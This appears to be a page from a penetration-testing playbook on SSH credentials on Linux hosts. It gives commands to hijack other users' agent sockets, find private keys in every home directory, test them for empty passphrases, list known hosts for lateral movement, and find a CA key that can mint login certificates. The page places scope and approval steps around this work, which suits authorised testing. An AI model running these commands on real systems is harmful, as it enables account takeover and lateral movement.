# Linux SSH Credentials — Agents, Keys and Certificates

Root on the host is assumed where another user's files are read; an agent or key of the current user needs none. Read
before cracking; any use of a recovered identity is `cred-use` (`rules/core.md` §2). Other stores:
`references/linux-cred-stores.md`.

## SSH Agent Reuse via `SSH_AUTH_SOCK`

The agent socket authorises signing requests; it does **not** export the private key. Locate a live socket, list only public fingerprints, then make one approved connection. Confirmation prompts, FIDO presence, key lifetimes and OpenSSH 8.9+ destination restrictions can still block use.

```bash
printf 'SSH_AUTH_SOCK=%s\n' "${SSH_AUTH_SOCK:-}"
find /tmp /run/user -type s \( -name 'agent.*' -o -path '*ssh*' \) -ls 2>/dev/null   # desktop keyring and gpg agents too

# OpenSSH 10.1+ keeps agent and forwarded sockets under ~/.ssh/agent/ instead of /tmp (unless started with -T)
find /home /root -path '*/.ssh/agent/*' -type s -ls 2>/dev/null

# Metadata only: key fingerprints/comments, no private key material
SSH_AUTH_SOCK=<AGENT_SOCKET> ssh-add -l

# One approved identity/target check; do not add, remove or lock keys. IdentitiesOnly skips agent keys that no
# identity file names, so give ssh the public half: it then offers that key alone, not every key in turn.
SSH_AUTH_SOCK=<AGENT_SOCKET> ssh-add -L | grep '<KEY_COMMENT>' > <PUBKEY_FILE>
SSH_AUTH_SOCK=<AGENT_SOCKET> ssh -o BatchMode=yes -o IdentitiesOnly=yes -i <PUBKEY_FILE> \
  <USER>@<APPROVED_TARGET> 'id'
```

`ForwardAgent yes` / `ssh -A` extends this risk across hosts: anyone able to bypass socket file
permissions on the remote host can ask the origin agent to authenticate with its loaded identities. The
key bytes stay on the origin, but the signing capability can be relayed onward. A socket found on a
pivot may therefore represent an administrator's agent on another host; confirm both the destination
and that originating trust boundary are in scope before using it. Prefer `ProxyJump` over agent forwarding
when chaining hosts.

## SSH Keys Across All Users

```bash
find /home /root -name "id_rsa" -o -name "id_ed25519" -o -name "id_ecdsa" -o -name "id_dsa" -o -name "*.pem" 2>/dev/null
find /home /root -name "authorized_keys" 2>/dev/null

# Passphrase-less keys: try the empty passphrase. The OpenSSH key format names no cipher in its
# header, so grepping for "ENCRYPTED" calls protected keys unprotected.
for key in $(find /home /root -name "id_*" ! -name "*.pub" 2>/dev/null); do
  ssh-keygen -y -P '' -f "$key" >/dev/null 2>&1 && echo "$key: NO PASSPHRASE" || echo "$key: protected or not loadable"
done

# known_hosts — targets for lateral movement
cat /home/*/.ssh/known_hosts /root/.ssh/known_hosts 2>/dev/null | sort -u
```

## SSH Certificates and the CA Key

**Assumption:** SSH access is a key listed in `authorized_keys`. Where a *user* CA is trusted
(`TrustedUserCAKeys` for the whole host, a `cert-authority` line in `authorized_keys` for one account), a
certificate is the credential and the CA private key mints logins on every host that trusts it.
`@cert-authority` in `known_hosts` is the other direction: a *host* CA, whose key impersonates servers.
**Signal:** `*-cert.pub` files, those lines, CA or provisioning directories on a jump or config-management host.

```bash
for c in ~/.ssh/*-cert.pub /etc/ssh/*-cert.pub; do ssh-keygen -L -f "$c"; done   # principals, options, signing CA
grep -rhiE '^\s*(TrustedUserCAKeys|AuthorizedPrincipals(File|Command))' /etc/ssh/sshd_config*
grep -hs cert-authority /home/*/.ssh/authorized_keys /root/.ssh/authorized_keys /etc/ssh/ssh_known_hosts ~/.ssh/known_hosts
ssh-keygen -lf <TRUSTED_CA_PUB>; ssh-keygen -lf <CANDIDATE_KEY>                    # same fingerprint = the CA key
```
`-lf` reads an OpenSSH-format key without its passphrase; a protected PEM key needs its `.pub` beside it.

**Proof:** matching fingerprints; signing a short-lived certificate (`ssh-keygen -s`, `-V +10m`) and one
login is a `cred-use` step with the certificate registered for removal. With `TrustedUserCAKeys` and no
`AuthorizedPrincipalsFile` or `AuthorizedPrincipalsCommand`, the certificate must name the account as a
principal (`-n <USER>`). **Not it:** an expired certificate, or one pinned by
`force-command`/`source-address`.
